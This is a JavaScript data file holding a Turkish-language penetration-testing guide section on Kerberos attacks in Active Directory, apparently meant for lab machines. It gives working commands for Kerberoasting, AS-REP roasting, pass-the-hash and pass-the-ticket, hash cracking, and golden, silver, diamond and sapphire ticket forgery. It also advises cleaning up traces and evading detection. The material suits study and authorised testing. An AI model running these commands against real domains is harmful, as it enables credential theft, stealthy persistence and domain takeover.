/* Section 4 — Kerberos Attacks */
window.GW.push({
  id: "kerberos",
  num: 4,
  navTitle: "Kerberos Attacks",
  title: "Kerberos Attacks",
  stage: "kerberos",
  intro:
    "<p>Kerberos, AD'nin kalbidir — ve saldırganın en verimli av alanı. Bu bölüm <strong>elinde geçerli bir " +
    "domain cred (ya da NT hash) varken</strong> Kerberos'u nasıl silaha çevireceğini anlatır: SPN'li servis " +
    "hesaplarını çevrimdışı kır (<b>Kerberoast</b>), preauth kapalı hesapların TGT'sini yakala (<b>AS-REP</b>), " +
    "NT hash'i bilete çevirip Kerberos-only servise geç (<b>OverPtH / PtT</b>), ve DA sonrası kalıcılık için " +
    "<b>altın / gümüş / diamond / sapphire</b> bilet üret.</p>" +
    "<p>Her teknik <b>hangi enum çıktısında</b> devreye girer — bunu 🎯 satırından takip et. Kerberos araçları " +
    "IP değil <code>FQDN</code> ister ve DC saatine <b>±5 dk</b> bağımlıdır; ilk hata alırsan doğrudan " +
    "<b>Clock Skew</b> tekniğine bak.</p>",
  callouts: [
    { kind: "tip", text: "**hashcat modları ezber:** Kerberoast (TGS) = `13100` · AS-REP = `18200` · NetNTLMv2 = `5600` · ham NTLM = `1000`. Yanlış mod = boşuna 4 saat GPU. Wordlist: `/usr/share/wordlists/rockyou.txt`, sonra `--rules best64`." },
    { kind: "warn", text: "**FQDN + saat şart:** Kerberos araçları hedefi `dc01.corp.local` gibi FQDN ile ister (IP ile `KRB_AP_ERR_...` alırsın) ve DC saatinden **>5 dk** sapmada `KRB_AP_ERR_SKEW` verir. FQDN'i `/etc/hosts`'a ekle, saati [[recon]]/bu bölümdeki Clock Skew tekniğiyle senkronize et." }
  ],
  tables: [
    {
      title: "Kerberos saldırı hızlı kartı — “hangi ön koşul → hangi saldırı”",
      headers: ["Saldırı", "Ön koşul", "Hedef hesap özelliği", "hashcat mod"],
      rows: [
        ["**Kerberoasting**", "Herhangi bir geçerli domain cred", "`servicePrincipalName` set (servis hesabı)", "<span class='port-open'>13100</span>"],
        ["**AS-REP Roasting**", "Cred gerekmez (sadece kullanıcı adı)", "`DONT_REQ_PREAUTH` bayrağı açık", "<span class='port-open'>18200</span>"],
        ["**Targeted Kerberoast**", "Hedefte `GenericWrite`/`GenericAll` ([[acl]])", "SPN'i **sen** yazıyorsun, sonra siliyorsun", "<span class='port-open'>13100</span>"],
        ["**Silver Ticket**", "Servis hesabı NT/AES hash + domain SID", "Tek servise (SPN) sahte PAC — DC'ye dokunmaz", "— (offline forge)"],
        ["**Golden Ticket**", "`krbtgt` hash + domain SID (DA sonrası)", "Tüm domain, istediğin kullanıcı/grup", "— (offline forge)"],
        ["**OverPtH / PtT**", "NT hash veya AES anahtarı ([[dumping]])", "Hash → TGT, Kerberos-only host'a lateral", "— (ticket)"]
      ]
    }
  ],
  techniques: [
    {
      id: "kerberoasting",
      title: "Kerberoasting",
      term: "GetUserSPNs / Rubeus kerberoast",
      when: "Elinde EN AZ BİR geçerli domain cred var ([[enum]]/[[preauth]] sonrası) ve BloodHound/LDAP'ta `servicePrincipalName` dolu hesaplar (svc_sql, svc_web, MSSQLSvc...) görüyorsun. İlk refleks: hepsini roast et, çevrimdışı kır.",
      prereq: "Geçerli domain kullanıcı/parola VEYA NT hash. Hedef hesapta SPN kayıtlı olmalı. Yetki yükseltmeye gerek yok — herhangi bir authenticated user roast isteyebilir.",
      commands: [
        { label: "impacket", code: "# geçerli cred ile TÜM kerberoastable SPN hesaplarını iste\nimpacket-GetUserSPNs -request -dc-ip $DC_IP $DOMAIN/$USER:$PASS -outputfile ker.txt\n\n# tek hedef hesap:  -request-user svc_sql\n# NT hash ile (parola yoksa):  -hashes $HASH" },
        { label: "nxc", code: "# nxc tek komutta SPN'leri bulur + roast eder\nnxc ldap $DC_IP -u $USER -p $PASS --kerberoasting ker.txt" },
        { label: "Rubeus", code: "# domain-joined host içindeysen: otomatik tüm SPN'leri roast et\nRubeus.exe kerberoast /outfile:ker.txt /nowrap\n\n# sadece zayıf RC4 (kırması kolay) hesaplar:  /rc4opsec" },
        { label: "hashcat", code: "# çevrimdışı kır — Kerberoast (TGS-REP) = mod 13100\nhashcat -m 13100 ker.txt /usr/share/wordlists/rockyou.txt --force\nhashcat -m 13100 ker.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule\n\n# john alternatifi\njohn --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt ker.txt" }
      ],
      output: "`$krb5tgs$23$*svc_sql$CORP.LOCAL$...` formatında TGS hash'leri (`$23$` = zayıf RC4, `$17$/$18$` = AES). `-m 13100` ile kırılınca servis hesabının açık parolası düşer. Servis hesapları sık sık yüksek yetkili (bazen DA) olur.",
      next: "Parola kırıldı → yeni cred ile [[enum]]'u yeniden çalıştır (BloodHound `owned` işaretle), [[acl]] yollarını kontrol et. Servis hesabı yerel admin/DA ise doğrudan [[dumping]] (secretsdump). MSSQLSvc kırıldıysa [[mssql]].",
      stuck: "`KRB_AP_ERR_SKEW` → saati senkronla (bu bölümdeki Clock Skew). `KDC_ERR_C_PRINCIPAL_UNKNOWN` → FQDN/realm yanlış, `-dc-host $DC_HOST` ekle. Hiç SPN dönmüyorsa hesaplar AES-only olabilir, yine de `$18$` hash'leri kır (yavaş). Hash kırılmıyorsa parola güçlü → başka vektöre geç, sözlüğü büyütme çukuruna düşme.",
      boxes: ["Active", "Sauna", "Support", "Blackfield", "Timelapse"],
      deeper: "HackTricks → Kerberoast · harmj0y → Kerberoasting Revisited"
    },
    {
      id: "targeted-kerberoast",
      title: "Targeted Kerberoasting",
      term: "SPN ekle → roast → temizle",
      when: "BloodHound'da bir hedef kullanıcı üzerinde `GenericWrite` / `GenericAll` / `WriteProperty(servicePrincipalName)` yetkin var ama hedefin ŞU AN SPN'i YOK. SPN'i sen geçici olarak yazıp o hesabı kerberoastable yaparsın.",
      prereq: "Hedef user objesi üzerinde `GenericWrite`/`GenericAll` ya da servicePrincipalName üzerinde yazma yetkisi (ACL yolu — [[acl]]). Bir de kendi geçerli cred'in.",
      commands: [
        { label: "bloodyAD", code: "# 1) hedefe SAHTE SPN yaz (GenericWrite/GenericAll gerekir)\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS \\\n  set object victim servicePrincipalName 'HOST/tgtfake'" },
        { label: "PowerShell", code: "# host içinde PowerView ile SPN set et\nSet-DomainObject -Identity victim -Set @{serviceprincipalname='HOST/tgtfake'} -Verbose" },
        { label: "impacket", code: "# 2) artık 'victim' kerberoastable — TGS iste\nimpacket-GetUserSPNs -request-user victim -dc-ip $DC_IP $DOMAIN/$USER:$PASS -outputfile ker.txt\nhashcat -m 13100 ker.txt /usr/share/wordlists/rockyou.txt --force" },
        { label: "bloodyAD", code: "# 3) İZ TEMİZLE — eklediğin SPN'i MUTLAKA geri al!\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS \\\n  remove object victim servicePrincipalName 'HOST/tgtfake'" },
        { label: "targetedKerberoast", code: "# hepsini otomatik yapan araç (yazma yetkin olan tüm hesaplara set→roast→cleanup)\npython3 targetedKerberoast.py -v -d $DOMAIN -u $USER -p $PASS --dc-ip $DC_IP" }
      ],
      output: "victim için `$krb5tgs$23$*victim$...` hash'i. Kırılınca hedef kullanıcının parolası. Temizlik adımı sonrası hesap eski (SPN'siz) haline döner — DC'de kalıcı iz bırakmazsın.",
      next: "Parola kırıldı → [[acl]]'deki bir sonraki edge (ör. ForceChangePassword, AddMember) veya [[dumping]]. Kıramadıysan aynı ACL ile ForceChangePassword / shadow-credentials ([[adcs]]) dene.",
      stuck: "SPN yazılamıyorsa yetkin gerçekten GenericWrite/All değildir (BloodHound'da edge'i doğrula). `HOST/tgtfake` çakışırsa benzersiz bir string kullan. Temizliği UNUTMA — kalan sahte SPN mavi takıma sırıtır. Bu tekniğin tamamı bir ACL istismarıdır → [[acl]].",
      boxes: ["Escape", "Support", "Cascade", "Blackfield"],
      deeper: "ired.team → Kerberoast w/o SPN · ShutdownRepo/targetedKerberoast"
    },
    {
      id: "asrep-roasting",
      title: "AS-REP Roasting (özet)",
      term: "GetNPUsers -no-pass",
      when: "Bir hesapta `DONT_REQUIRE_PREAUTH` bayrağı açık (BloodHound: `Does not require Kerberos preauth`). O zaman CRED OLMADAN AS-REP alıp çevrimdışı kırabilirsin. Detaylı username-enum + brute akışı [[preauth]]'ta.",
      prereq: "Preauth kapalı en az bir hesap adı. Kullanıcı listesi varsa cred'siz tarayabilirsin; yoksa geçerli bir cred ile domain genelini süz.",
      commands: [
        { label: "impacket", code: "# preauth kapalı hesapları -no-pass ile roast et (cred gerekmez)\nimpacket-GetNPUsers -dc-ip $DC_IP -request -format hashcat -outputfile asrep.txt \\\n  $DOMAIN/ -usersfile users.txt\n\n# tek kullanıcı biliniyorsa:\nimpacket-GetNPUsers -dc-ip $DC_IP -no-pass -request $DOMAIN/svc_backup" },
        { label: "nxc", code: "# geçerli cred varsa: domain genelinde preauth-off hesapları bul + roast\nnxc ldap $DC_IP -u $USER -p $PASS --asreproast asrep.txt" },
        { label: "Rubeus", code: "# domain-joined host içinde\nRubeus.exe asreproast /format:hashcat /outfile:asrep.txt /nowrap" },
        { label: "hashcat", code: "# AS-REP = mod 18200\nhashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt --force" }
      ],
      output: "`$krb5asrep$23$svc_backup@CORP.LOCAL:...` hash'i. `-m 18200` ile kırılınca parola. Hiç cred yokken bile domain'e ilk ayak basma vektörü olabilir.",
      next: "Kırılan cred → [[enum]] tekrar + [[acl]]. Tam preauth/username-enum stratejisi ve lockout güvenli brute için [[preauth]].",
      stuck: "`KDC_ERR_PREAUTH_REQUIRED` demek o hesapta preauth AÇIK (roastlanamaz) — normal, listeden düşür. Boş dönerse önce geçerli cred'le `--asreproast` çalıştırıp gerçekten preauth-off hesap var mı gör. Mod karıştırma: AS-REP=18200 (Kerberoast=13100 DEĞİL).",
      boxes: ["Sauna", "Forest", "Blackfield"],
      deeper: "HackTricks → AS-REP Roasting · bkz. [[preauth]]"
    },
    {
      id: "ptt-overpth",
      title: "Pass-the-Ticket / OverPass-the-Hash",
      term: "getTGT / Rubeus asktgt /ptt",
      when: "Elinde NT hash (veya AES anahtarı) var ([[dumping]] sonrası) ve NTLM'in kapalı olduğu ya da Kerberos-only bir servise/host'a geçmek istiyorsun. Hash'i doğrudan bir Kerberos TGT'ye çevirirsin (OverPass-the-Hash).",
      prereq: "Kullanıcının NT hash'i (`$HASH`) ya da AES256 anahtarı. Hedef FQDN çözülebiliyor (`/etc/hosts`) ve saat senkron.",
      commands: [
        { label: "impacket", code: "# NT hash → TGT (.ccache). Bu = OverPass-the-Hash\nimpacket-getTGT -dc-ip $DC_IP $DOMAIN/$USER -hashes $HASH\n\n# AES256 anahtarın varsa daha OPSEC-safe (RC4 downgrade alarmı yok):\nimpacket-getTGT -dc-ip $DC_IP $DOMAIN/$USER -aesKey <aes256key>" },
        { label: "Linux", code: "# bileti ortama yükle → artık -k -no-pass ile Kerberos auth\nexport KRB5CCNAME=$(pwd)/$USER.ccache\nklist                          # bileti doğrula\nnxc smb $DC_HOST -k --use-kcache\nimpacket-psexec -k -no-pass $DOMAIN/$USER@$DC_HOST" },
        { label: "Rubeus", code: "# Windows host: OverPass-the-Hash, TGT'yi belleğe enjekte et (/ptt)\nRubeus.exe asktgt /user:$USER /rc4:<nthash> /domain:$DOMAIN /dc:$DC_HOST /ptt\n\n# AES256 ile (tercih edilen):\nRubeus.exe asktgt /user:$USER /aes256:<key> /domain:$DOMAIN /dc:$DC_HOST /ptt" },
        { label: "Rubeus", code: "# hazır bir .kirbi bileti belleğe enjekte et (saf Pass-the-Ticket)\nRubeus.exe ptt /ticket:ticket.kirbi\n\n# mimikatz PtT alternatifi (host içinde)\n# sekmede:  kerberos::ptt ticket.kirbi" }
      ],
      output: "`klist`'te `Default principal: $USER@$DOMAIN` ve TGT satırı. Enjekte edilen biletle `dir \\\\$DC_HOST\\c$` çalışır; Linux tarafında `-k` bayraklı impacket/nxc komutları parola sormadan geçer.",
      next: "TGT ile hedef host'ta kod çalıştır (psexec/wmiexec `-k`) → [[privesc]]/[[domainpriv]]. Kerberos delegation zinciri kurulacaksa [[delegation]]. DA'ya ulaştıysan [[dumping]] (DCSync).",
      stuck: "`KRB_AP_ERR_SKEW` → saati senkronla. `KRB_AP_ERR_MODIFIED` → yanlış hash/enctype (RC4 yerine AES iste ya da tam tersi). `-k` komutu IP ile patlarsa FQDN kullan (`$DC_HOST`) ve `KRB5CCNAME`'in mutlak yolu gösterdiğini doğrula. Bilet 10 saat sonra dolar → yeniden `getTGT`.",
      boxes: ["Blackfield", "Forest", "Timelapse", "Sauna"],
      deeper: "ired.team → OverPass-the-Hash · Rubeus wiki → asktgt/ptt"
    },
    {
      id: "golden-silver-ticket",
      title: "Golden / Silver / Diamond / Sapphire Ticket",
      term: "ticketer / mimikatz golden",
      when: "DA'ya (ya da bir servis hesabına) ulaştıktan SONRA KALICILIK ve serbest impersonation için. Golden = `krbtgt` hash'iyle tüm domain; Silver = tek servis hash'iyle tek SPN (sessiz); Diamond/Sapphire = gerçek bir TGT'yi taklit ederek daha OPSEC-safe forge.",
      prereq: "**Golden/Diamond/Sapphire:** `krbtgt` hesabının NT veya AES hash'i (yalnız DCSync/DA sonrası — [[dumping]]) + domain SID. **Silver:** hedef servis hesabının (ya da makine hesabının `MACHINE$`) hash'i + domain SID.",
      commands: [
        { label: "impacket", code: "# domain SID'i al (ticketer için ŞART)\nimpacket-lookupsid $DOMAIN/$USER:$PASS@$DC_IP | grep -i 'Domain SID'\n# PowerView (host içinde):  Get-DomainSID" },
        { label: "impacket", code: "# GOLDEN — krbtgt hash ile Administrator gibi TGT üret (10 yıl geçerli)\nimpacket-ticketer -nthash <krbtgt_nt> -domain-sid $DOMAIN_SID -domain $DOMAIN administrator\nexport KRB5CCNAME=administrator.ccache\nimpacket-psexec -k -no-pass $DOMAIN/administrator@$DC_HOST" },
        { label: "mimikatz", code: "# GOLDEN — mimikatz ile (host içinde, /ptt direkt enjekte eder)\n# kerberos::golden /user:Administrator /domain:$DOMAIN /sid:$DOMAIN_SID /krbtgt:<krbtgt_nt> /ptt\n# AES için:  /aes256:<krbtgt_aes256>  (RC4 alarmı olmaz)" },
        { label: "impacket", code: "# SILVER — servis/makine hesabı hash'i + hedef SPN (DC'ye HİÇ gitmez, çok sessiz)\nimpacket-ticketer -nthash <service_nt> -domain-sid $DOMAIN_SID -domain $DOMAIN \\\n  -spn cifs/$DC_HOST administrator\n# SPN örnekleri:  cifs/ (dosya),  host/ (WMI/task),  mssqlsvc/ ([[mssql]]),  http/ (WinRM)" },
        { label: "Rubeus", code: "# DIAMOND — gerçek TGT iste, PAC'i krbtgt AES anahtarıyla yeniden imzala (golden'dan OPSEC'li)\nRubeus.exe diamond /krbkey:<krbtgt_aes256> /user:$USER /password:$PASS /domain:$DOMAIN \\\n  /dc:$DC_HOST /ticketuser:administrator /ticketuserid:500 /groups:512 /ptt" },
        { label: "impacket", code: "# SAPPHIRE — gerçek yetkili kullanıcının PAC'ini S4U ile alıp krbtgt ile imzala\nimpacket-ticketer -request -impersonate administrator -domain $DOMAIN \\\n  -user $USER -password $PASS -nthash <krbtgt_nt> -domain-sid $DOMAIN_SID sapphire" }
      ],
      output: "Forge edilmiş `.ccache`/`.kirbi` ve enjekte edilmiş TGT (`klist` → Administrator). Golden ile herhangi bir servise geçersin; Silver ile SADECE seçtiğin SPN'e (ör. `cifs/$DC_HOST` → C$ erişimi). Diamond/Sapphire biletleri geçerli PAC'e sahip olduğu için savunma araçlarına daha az sırıtır.",
      next: "Kalıcı DA erişimi → [[dumping]] (tüm domain secretsdump/DCSync), [[domainpriv]] (trust/child-domain), ve zinciri [[fullchain]]'de birleştir. Silver ile tek host'ta kod çalıştırıp [[privesc]].",
      stuck: "`KRB_AP_ERR_MODIFIED` (Silver) → yanlış servis hash'i ya da SPN; hedef makinenin gerçek `MACHINE$` hash'ini kullan. Golden'da SID yanlışsa (`$DOMAIN_SID` boş) `lookupsid` çıktısını tekrar al. RC4 golden bilet modern DC'de tetikleyebilir → AES256 anahtarı ile üret (Diamond/Sapphire tercih et).",
      boxes: ["Forest", "Blackfield", "Escape", "Cascade"],
      deeper: "HackTricks → Golden/Silver/Diamond Ticket · The Hacker Recipes → Kerberos forging"
    },
    {
      id: "clock-skew",
      title: "Clock Skew Düzeltme",
      term: "ntpdate / rdate / faketime",
      when: "Herhangi bir Kerberos aracı (getTGT, GetUserSPNs, psexec -k...) `KRB_AP_ERR_SKEW (Clock skew too great)` dönüyor. VPN gecikmesi/lab saati DC'den >5 dk sapmıştır. Devam etmeden ÖNCE saati düzelt.",
      prereq: "DC IP/FQDN erişilebilir. Saat değiştirmek için `sudo` (ya da saat bozmadan çalışmak için `faketime`).",
      commands: [
        { label: "Linux", code: "# yerel saati DC'ye senkronla (en yaygın çözüm)\nsudo ntpdate $DC_IP\n\n# NTP daemon çakışıyorsa önce kapat:\nsudo systemctl stop systemd-timesyncd\nsudo ntpdate $DC_IP" },
        { label: "Linux", code: "# ntpdate yoksa rdate kullan\nsudo rdate -n $DC_IP\n\n# ne kadar saptığını gör (senkrondan önce):\nsudo ntpdate -q $DC_IP" },
        { label: "faketime", code: "# saati BOZMADAN tek komut için sahte zaman (VPN'de tavsiye edilir)\nsudo apt install faketime\n# skew yaklaşık +7 saat ise, sadece o aracı offsetle çalıştır:\nfaketime -f +7h impacket-getTGT -dc-ip $DC_IP $DOMAIN/$USER:$PASS -hashes $HASH" }
      ],
      output: "`sudo ntpdate $DC_IP` çıktısında `adjust time server ... offset ...` satırı ve artık Kerberos araçlarının `KRB_AP_ERR_SKEW` VERMEDEN geçmesi. `date` DC saatiyle uyumlu görünür.",
      next: "Saat düzeldi → hata veren tekniğe geri dön (Kerberoasting / PtT / ticketer). Bilet aldıktan sonra normal akışa devam ([[dumping]]/[[domainpriv]]).",
      stuck: "`ntpdate` yoksa: `sudo apt install ntpdate` ya da `rdate -n`. Saat sürekli geri kayıyorsa `systemd-timesyncd`/`chrony`'i durdur (yoksa DC'yi ezmeye çalışır). Root yoksa saati değiştiremezsin → `faketime` ile offset ver. Offset yönü yanlışsa (`+`/`-`) `ntpdate -q` çıktısına bak.",
      boxes: ["Sauna", "Active", "Timelapse", "Forest"],
      deeper: "HackTricks → Kerberos clock skew · man ntpdate/faketime"
    }
  ],
  tablesAfter: [
    {
      title: "Kerberos hata kodları — “bunu gördün → bunu yap”",
      headers: ["Hata (KDC/AP)", "Anlamı", "Çözüm"],
      rows: [
        ["`KRB_AP_ERR_SKEW`", "Saat DC'den >5 dk sapmış", "`sudo ntpdate $DC_IP` → Clock Skew tekniği"],
        ["`KDC_ERR_PREAUTH_FAILED`", "Parola/hash yanlış", "Cred'i doğrula; **lockout eşiğine dikkat** ([[preauth]])"],
        ["`KDC_ERR_PREAUTH_REQUIRED`", "Hesapta preauth AÇIK", "AS-REP roast edilemez — hesabı listeden düşür"],
        ["`KDC_ERR_C_PRINCIPAL_UNKNOWN`", "Kullanıcı yok / yanlış realm", "Username enum; FQDN + `-dc-host $DC_HOST`"],
        ["`KRB_AP_ERR_MODIFIED`", "Servis anahtarı uyuşmuyor (Silver/PtT)", "Doğru servis/`MACHINE$` hash'i + doğru SPN kullan"],
        ["`KDC_ERR_ETYPE_NOSUPP`", "İstenen enctype desteklenmiyor", "RC4 yerine `-aesKey`/`/aes256` ver (ya da tersi)"]
      ]
    }
  ]
});
